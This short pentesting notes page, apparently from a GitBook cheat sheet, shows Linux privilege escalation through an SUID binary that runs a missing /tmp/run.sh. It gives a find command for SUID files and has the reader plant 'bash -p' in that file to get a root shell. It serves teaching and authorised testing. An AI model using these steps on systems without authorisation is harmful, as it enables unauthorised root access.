---
icon: id-card
---

# SUID Binary (Missing File) - Linux Privilege Escalation

#### Privilege escalation check for files with SUID rights:

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (1775).png" alt=""><figcaption></figcaption></figure>

Run a binary looking for a "run.sh" file in the /tmp directory without a specific route.

<figure><img src="../../.gitbook/assets/image (1776).png" alt=""><figcaption></figcaption></figure>

#### Create the "run.sh" file in /tmp with the following content to get a root shell:

```bash
bash -p
```

<figure><img src="../../.gitbook/assets/image (1777).png" alt=""><figcaption></figcaption></figure>
